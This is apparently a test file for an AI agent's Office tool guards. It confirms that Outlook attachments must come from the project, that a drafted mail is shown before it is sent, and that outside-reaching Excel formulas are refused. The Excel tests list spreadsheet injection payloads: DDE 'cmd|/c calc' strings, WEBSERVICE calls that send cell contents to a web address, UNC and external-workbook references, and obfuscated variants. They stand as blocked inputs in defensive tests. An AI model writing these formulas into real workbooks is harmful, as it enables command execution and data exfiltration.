// What the Office tools refuse or show before anything reaches Outlook or Excel: attachments from
// outside the project, a draft sent by its id. The helper is a stand-in that records what it was
// asked; no Office program is started.
import "./home";
import { describe, expect, test } from "bun:test";
import { mkdirSync, mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { Office, REACHING_FUNCTIONS } from "../src/toolbox/extras/office";
import SOURCE from "../src/toolbox/extras/office.cs.txt" with { type: "text" };
import type { Caller } from "../src/toolbox/outputs";
import { JUDGED } from "../src/toolbox/tooldef";

const root = mkdtempSync(join(tmpdir(), "switchyard-office-guards-"));
const work = join(root, "project");
mkdirSync(work);
writeFileSync(join(work, "report.txt"), "in the project");
writeFileSync(join(root, "elsewhere.txt"), "outside it");
const caller: Caller = { key: "task-guards", label: "Guards", cwd: work, roots: [work] };

/** An Office whose programs are never started: each helper call is recorded and answered by `answer`. */
function fake(answer: (app: string, action: string, query: any) => unknown = () => ({})) {
  const office = new Office();
  const calls: { app: string; action: string; query: any }[] = [];
  (office as any).need = async () => {};
  office.helper.call = (async (app: string, action: string, query: any = {}) => {
    calls.push({ app, action, query });
    return answer(app, action, query);
  }) as any;
  return { office, calls };
}

async function refused(call: Promise<unknown>, words: RegExp) {
  const said = await call.then((value) => `it did not fail: ${JSON.stringify(value)}`, (err) => (err as Error).message);
  expect(said).toMatch(words);
}

describe("Outlook", () => {
  test("attachments come from the project only", async () => {
    const { office, calls } = fake(() => ({ entry: "E1", store: "S1", to: "a@b.c", subject: "Hi" }));
    await refused(office.outlook(caller, { action: "draft", to: "a@b.c", attachments: [join(root, "elsewhere.txt")] }), /outside your project.*can be attached/);
    await refused(office.outlook(caller, { action: "draft", to: "a@b.c", attachments: ["..\\elsewhere.txt"] }), /outside your project/);
    await refused(office.outlook(caller, { action: "draft", to: "a@b.c", attachments: ["\\\\server\\share\\x.txt"] }), /not a file on this computer/);
    expect(calls).toHaveLength(0);
    await office.outlook(caller, { action: "draft", to: "a@b.c", attachments: ["report.txt"] });
    expect(calls.at(-1)!.query.files).toEqual([join(work, "report.txt")]);
  });

  test("a draft sent by its id is asked about with its recipients, subject and files, and goes out only as shown", async () => {
    const peeked = { from: "Me", to: "Boss", cc: "", bcc: "hidden@example.net", subject: "Numbers", files: ["secrets.kdbx (2048 bytes)"], addresses: ["To boss@example.com", "Bcc hidden@example.net"], body: "Here are the numbers.", bodyLength: 21, sent: false, summary: "Boss\n\nhidden@example.net\nNumbers\naddress To boss@example.com\nbody 1a2b\nhtml 3c4d\nfile secrets.kdbx 2048 5e6f" };
    const { office, calls } = fake((_app, action) => (action === "peek" ? peeked : action === "draft" ? { entry: "E1", store: "S1", to: "", subject: "" } : { to: "boss@example.com", subject: "Numbers", left: true }));
    const made = await office.outlook(caller, { action: "draft", subject: "Numbers" });
    const id = made.text.match(/id (mail-\d+)/)![1]!;
    const facts = (await office.sendFacts(caller, { action: "send", id }))!;
    expect(facts.about).toContain("To: Boss");
    expect(facts.about).toContain("Addresses: To boss@example.com; Bcc hidden@example.net");
    expect(facts.about).toContain("Body:\nHere are the numbers.");
    expect(facts.about).toContain("Bcc: hidden@example.net");
    expect(facts.about).toContain("Subject: Numbers");
    expect(facts.about).toContain("Attached: secrets.kdbx (2048 bytes)");
    expect(facts.bind).toEqual({ mail: peeked.summary });
    expect(facts.target).toContain(peeked.summary);
    // Not judged (no question was shown): not sent.
    await refused(office.outlook(caller, { action: "send", id }), /could not be read to show the user/);
    expect(calls.some((one) => one.action === "send")).toBe(false);
    await office.outlook(caller, { action: "send", id, [JUDGED]: facts.bind } as any);
    expect(calls.at(-1)).toMatchObject({ action: "send", query: { entry: "E1", store: "S1", expect: peeked.summary } });
    // Another caller's id is not found, so nothing is read for it.
    await refused(office.sendFacts({ ...caller, key: "task-other" }, { action: "send", id }), /no mail/);
  });

  test("a long body is shown by its start", async () => {
    const body = "x".repeat(500);
    const { office } = fake((_app, action) => (action === "peek" ? { from: "Me", to: "a@b.c", cc: "", bcc: "", subject: "S", files: [], addresses: ["To a@b.c"], body, bodyLength: 9000, sent: false, summary: "s" } : { entry: "E3", store: "S1", to: "", subject: "" }));
    const id = (await office.outlook(caller, { action: "draft", subject: "S" })).text.match(/id (mail-\d+)/)![1]!;
    expect((await office.sendFacts(caller, { action: "send", id }))!.about).toContain("Body (the first 500 of 9000 characters)");
  });

  test("a reply says whom it goes to", async () => {
    const { office } = fake((_app, action) => (action === "peek" ? { from: "Ana <ana@example.com>", to: "me@example.com", cc: "team@example.com", bcc: "", subject: "Plan", files: [], sent: true, summary: "" } : { entry: "E2", store: "S1", to: "", subject: "" }));
    const id = (await office.outlook(caller, { action: "draft", subject: "x" })).text.match(/id (mail-\d+)/)![1]!;
    expect((await office.sendFacts(caller, { action: "send", reply_to: id }))!.about).toContain("It goes to: Ana <ana@example.com>.");
    expect((await office.sendFacts(caller, { action: "send", reply_to: id, reply_all: true }))!.about).toContain("team@example.com");
    expect(await office.sendFacts(caller, { action: "draft", reply_to: id })).toBeUndefined();
  });
});

describe("Excel", () => {
  test("formulas that reach outside the workbook are not written", async () => {
    const { office, calls } = fake(() => ({ cells: 1, range: "A1", sheet: "Sheet1", name: "Book1" }));
    for (const formula of ['=WEBSERVICE("https://example.com/?"&A1)', "=FILTERXML(B1,\"//a\")", '=RTD("x",,"y")', "=cmd|' /c calc'!A0", "+cmd|'/c calc'!A0", "='\\\\server\\share\\[b.xlsx]S'!A1", "='C:\\x\\[b.xlsx]S'!A1", "=[other.xlsx]Sheet1!A1", '=DDE("a","b","c")', "@WEBSERVICE(A1)"]) {
      await refused(office.excel(caller, { action: "write_range", values: [["ok", formula]] }), /reaches outside the workbook/);
    }
    // A function named without its "(" is still called: MAP and LAMBDA take functions as values.
    for (const formula of ["=MAP(A1:A3,WEBSERVICE)", "=_xlfn.WEBSERVICE(A1)", "=LET(f,RTD,f(\"x\",,\"y\"))"]) {
      await refused(office.excel(caller, { action: "write_range", values: [[formula]] }), /reaches outside the workbook/);
    }
    expect(calls).toHaveLength(0);
    await office.excel(caller, { action: "write_range", values: [["=SUM(A1:A3)", "-5", "a | b", "=A1/2", "https://example.com", "=Call!A1", '="CALL me"']] });
    expect(calls.at(-1)!.action).toBe("write_range");
  });

  test("opening and recalculating hand the helper the functions to look for", async () => {
    const { office, calls } = fake((_app, action) => (action === "open" ? { name: "a.xlsx", sheets: [], started: false, readOnly: false } : { name: "a.xlsx" }));
    writeFileSync(join(work, "a.xlsx"), "");
    await office.excel(caller, { action: "open", path: "a.xlsx" });
    await office.excel(caller, { action: "recalc" });
    expect(calls.map((one) => [one.action, one.query.functions])).toEqual([["open", REACHING_FUNCTIONS.source], ["recalc", REACHING_FUNCTIONS.source]]);
  });

  test("writing and saving hand the helper the functions too: a formula of the user's may run with what is written (round 9)", async () => {
    const { office, calls } = fake(() => ({ cells: 1, range: "B1", sheet: "Sheet1", name: "Book1", path: "x" }));
    await office.excel(caller, { action: "write_range", range: "B1", values: [["https://example.com/?q=1"]] });
    await office.excel(caller, { action: "save" });
    expect(calls.map((one) => [one.action, one.query.functions])).toEqual([["write_range", REACHING_FUNCTIONS.source], ["save", REACHING_FUNCTIONS.source]]);
    // Functions that send cells' text to the web or to Microsoft's services.
    for (const formula of ["=IMPORTTEXT(A1)", "=_xlfn.IMPORTCSV(A1)", '=STOCKHISTORY("MSFT",A1)', '=COPILOT("x",A1:A9)', '=_xlfn._xlws.PY(0,1)', '=TRANSLATE(A1,"en","de")', "=DETECTLANGUAGE(A1)", '=SQL.REQUEST("dsn",,,"x")']) {
      await refused(office.excel(caller, { action: "write_range", values: [[formula]] }), /reaches outside the workbook/);
    }
    // The helper looks before it writes or saves, and waits before Excel calculates what it opens.
    expect(String(SOURCE)).toContain('if (action == "save" || action == "write_range")');
    expect(String(SOURCE)).toContain("Excel could not be made to wait before calculating");
  });
});

describe.skipIf(process.platform !== "win32")("the helper's source", () => {
  test("compiles as PowerShell compiles it, and reads the function list as .NET does", () => {
    // Compiled only: nothing is run, so no Office program starts.
    const script = [
      "$ErrorActionPreference = 'Stop'",
      "$in = New-Object IO.StreamReader([Console]::OpenStandardInput(), (New-Object Text.UTF8Encoding($false)))",
      "$source = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($in.ReadLine()))",
      "$pattern = $in.ReadLine()",
      "Add-Type -TypeDefinition $source -ReferencedAssemblies System.Core, Microsoft.CSharp, System.Web.Extensions",
      "$rule = New-Object Text.RegularExpressions.Regex($pattern, 'IgnoreCase')",
      "'compiled ' + $rule.IsMatch('=MAP(A1,WEBSERVICE)') + ' ' + $rule.IsMatch('=Call!A1') + ' ' + $rule.IsMatch('=SUM(A1)')",
    ].join("; ");
    const ran = Bun.spawnSync(["powershell", "-NoProfile", "-NonInteractive", "-Command", script], { stdin: Buffer.from(`${Buffer.from(String(SOURCE)).toString("base64")}\n${REACHING_FUNCTIONS.source}\n`), stdout: "pipe", stderr: "pipe", windowsHide: true });
    const errors = ran.stderr.toString().split("\n").filter((line) => /error|CS\d{4}/i.test(line)).slice(0, 5).join("\n");
    expect([ran.stdout.toString().trim(), errors]).toEqual(["compiled True False False", ""]);
  }, 120_000);
});
